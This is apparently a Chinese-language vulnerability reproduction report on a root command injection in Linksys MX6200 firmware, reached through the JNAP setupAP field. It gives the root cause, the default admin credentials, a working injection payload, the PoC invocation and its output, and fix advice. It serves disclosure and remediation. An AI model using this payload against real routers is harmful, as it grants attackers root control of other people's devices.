# JNAP nodes/smartconnect/BTRequestStartSmartConnectClient 的 setupAP 参数命令注入（root RCE）

**复现结果：PASS**

| 项目 | 值 |
|---|---|
| 漏洞编号 | VULN-bt-smartconnect-setupap-rce |
| 目标软件 | Linksys MX6200 (Velop Pro 6E) 固件 1.0.14.216738 |
| 实验镜像 | mx6200:1.0.14.216738（sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86） |
| 严重性（CVSS 3.1） | 7.2（`CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H`，需管理员认证） |
| PoC | poc/VULN-bt-smartconnect-setupap-rce.py |
| 证据 | evidence/VULN-bt-smartconnect-setupap-rce.pcap（63 帧，sha256 4c720ea6f4daaed4be13b5d1e6e9b6bebcbdabe136db6cf8668b9ddb2bf32aca） |
| 本次 nonce | RV-8e1ce7cc06d2dd2d |
| 复现日期 | 2026-12-19（UTC） |
| 验证方式 | repro-verify.sh 重跑 PoC 并校验 PCAP 含本次 nonce |

## 结论

JNAP action `nodes/smartconnect/BTRequestStartSmartConnectClient` 的字符串字段 `setupAP` 被拼进 `/etc/init.d/run_central.sh -S <value> &` 并交给 `io.popen`（`bluetooth.lua` 的 `btRunCentralCommand`），未做 shell 转义。管理员认证后发送 `x & id > /www/ui/local/dynamic/rv_bt_smc_setupap; echo <nonce> >> ...; #`，JNAP 返回 OK，随后经 HTTPS 读回 `/ui/local/dynamic/rv_bt_smc_setupap` 得到 `uid=0 gid=0 groups=0` 与本次 nonce。

## 根因

`usr/local/lib/lua/5.1/bluetooth.lua`：

```lua
_M.RUN_CENTRAL_CMD  = '/etc/init.d/run_central.sh %s &'
_M.RUN_CENTRAL2_CMD = '/etc/init.d/run_central2.sh %s &'
local function btRunCentralCommand(option, value)
    ...
    local file = io.popen(_M.RUN_CENTRAL_CMD:format(command))
end
```

`command` 由 `option`（`-s`/`-S` 等短选项）与 `value` 拼成，`value` 没有经过 `util.shellEscape()`，直接进入 `io.popen` 的 shell 命令。调用链：

- smartconnect 变体：`smartconnect.lua:249` `bluetooth.btGetSmartConnectStatus(input.pin)`（`-s`，`run_central.sh`）；`smartconnect.lua:315` `bluetooth.btStartSmartConnectClient(input.setupAP)`（`-S`，`run_central.sh`）。
- btsmartconnect 变体：`btsmartconnect.lua:115` `bluetooth.btGetSmartConnectStatus2(input.pin)`（`-s`，`run_central2.sh`）；`btsmartconnect.lua:203` `bluetooth.btStartSmartConnectClient2(input.setupAP)`（`-S`，`run_central2.sh`）。

请求体 JSON 字符串需要通过 JNAP schema 的类型检查（`pin`/`setupAP` 为字符串），但内容不做 shell 转义校验；`bluetooth.lua` 的 `btRunCentralCommand`/`btRunCentralCommand2` 只做 `option .. ' ' .. value` 拼接后 `format`。

## 前置条件

JNAP 管理员认证（本固件默认 `admin:admin`，见 `VULN-default-admin-creds`，也可为已修改过的管理员口令）；设备处于 SmartConnect Master 模式（`nodes/smartmode/GetDeviceMode` 为 `Master`；未配置设备可用 `nodes/smartmode/SetDeviceMode {"mode":"Master"}` 设置）。
实验环境：主机 macOS arm64 + Docker Desktop；镜像 `mx6200:1.0.14.216738`（digest `sha256:30a8cc61a9ef8c879fb8c485297d091eb89bcb96972168651a8f730b4c173f86`）以 `docker run -itdP` 启动，容器内用 `qemu-arm-static` 运行厂商 ARM32 rootfs，入口 `entry.sh` 启动厂商 `syseventd` 与 `lighttpd 1.4.39`（HTTP :80 / HTTPS :443，JNAP 同时监听明文 :80 与 TLS :443）。

## 对照与触发

- 对照：不带 `X-Jnap-Authorization` 的同一 action → `_ErrorUnauthorized`。
- 前置：`nodes/smartmode/GetDeviceMode` 为 `Master`（若为 Unconfigured 则先 `SetDeviceMode` Master）。
- 触发：`POST /JNAP/`（明文 :80）带 Basic `admin:admin` 与 payload `{"setupAP": "x & id > /www/ui/local/dynamic/rv_bt_smc_setupap; echo <nonce> >> /www/ui/local/dynamic/rv_bt_smc_setupap; #"}` → HTTP 200 `{"result":"OK"...}`。
- 回读：`GET https://127.0.0.1:(80 端口+1)/ui/local/dynamic/rv_bt_smc_setupap` → 200，内容为 `uid=0 gid=0 groups=0` 与本次 nonce。

源码位置：`JNAP/modules/smartconnect_server.lua`（action 注册与处理器）、`usr/local/lib/lua/5.1/bluetooth.lua`（`io.popen` 调用点）。

## 影响

认证后（或凭默认口令 `admin:admin` 后）以 root 执行任意命令（`id` 输出 `uid=0`），完全控制路由器固件用户态：读取/篡改配置、安装持久化、修改系统分区（overlay rw）。

## 证据与绑定

- PCAP：`evidence/VULN-bt-smartconnect-setupap-rce.pcap`，sha256 `4c720ea6f4daaed4be13b5d1e6e9b6bebcbdabe136db6cf8668b9ddb2bf32aca`，63 帧，抓包接口 `lo0`，BPF 过滤 `tcp port 56910 or tcp port 56911`。
- 抓包窗口（UTC）：2026-12-19T04:39:45Z → 2026-12-19T04:39:46Z。
- 本次 nonce：`RV-8e1ce7cc06d2dd2d`。PoC 把 `REPRO_NONCE` 以 `X-Repro-Nonce` 请求头带进明文 HTTP 请求（HTTPS 端口上的请求被 TLS 加密，故 HTTPS PoC 另向明文 HTTP 端口发一次带 nonce 的 JNAP 请求作为绑定载体）；PCAP 原始字节中可检出该 nonce。
- 复跑命令（在同一实验网关上）：

```bash
REPRO_NONCE=RV-8e1ce7cc06d2dd2d python3 poc/VULN-bt-smartconnect-setupap-rce.py --target http://127.0.0.1:56910
```
- 校验命令：`repro-verify.sh poc/VULN-bt-smartconnect-setupap-rce.py --target http://127.0.0.1:56910 --cve VULN-bt-smartconnect-setupap-rce --pcap evidence/VULN-bt-smartconnect-setupap-rce.pcap --nonce RV-8e1ce7cc06d2dd2d --report REPORT-VULN-bt-smartconnect-setupap-rce.md --update-manifest`（本报告撰写时已执行）。

## PoC 实测输出

```text
target=http://127.0.0.1:56910 host=127.0.0.1 http=56910 https=56911 nonce=RV-8e1ce7cc06d2dd2d
payload='x & id > /www/ui/local/dynamic/rv_bt_smc_setupap; echo RV-8e1ce7cc06d2dd2d >> /www/ui/local/dynamic/rv_bt_smc_setupap; #'
[PASS] control: no credentials -> _ErrorUnauthorized: result=_ErrorUnauthorized
[PASS] precondition: device already in Master mode: mode=Master
[PASS] trigger: authenticated setupAP injection accepted -> OK: HTTP 200 body='{\n"result": "OK",\n"output": {\n"requestId": "1524_1797655185"\n}\n}'
[PASS] readback: /ui/local/dynamic/rv_bt_smc_setupap contains root id output and nonce: HTTP 200 body[:120]='uid=0 gid=0 groups=0\nRV-8e1ce7cc06d2dd2d\n'
REPRO_VERDICT: PASS JNAP nodes/smartconnect/BTRequestStartSmartConnectClient setupAP=shell payload returned OK and executed `id` as root: HTTPS GET /ui/local/dynamic/rv_bt_smc_setupap -> 'uid=0 gid=0 groups=0'
```

## 边界与未验证部分

- 本次未测试其他 option 路径（`-c/-d/-D/-t`、`run_central.sh` 的 `-p` 等）是否同样未转义；仅验证了 `nodes/smartconnect/BTRequestStartSmartConnectClient` 的 `setupAP`。
- 依赖设备处于 Master 模式（PoC 会检查并尝试设置）；本实验箱以默认 `admin:admin` 认证，真实设备若已改口令则需该口令。
- 注入命令通过 `run_central*.sh` 运行；实验中该脚本存在并正常派生 `/bin/sh`，故命令确实执行。

## 修复建议

- 在 `bluetooth.lua` 中对 `pin`/`setupAP` 等所有传入 `format` 的值做 `util.shellEscape()`（或改用参数数组），不要让用户输入进入 shell 字符串。
- 对 `pin` 做纯数字校验、对 `setupAP` 做字符白名单校验。
- 修改默认管理员口令并限制 JNAP 管理面暴露（见 `VULN-default-admin-creds`）。
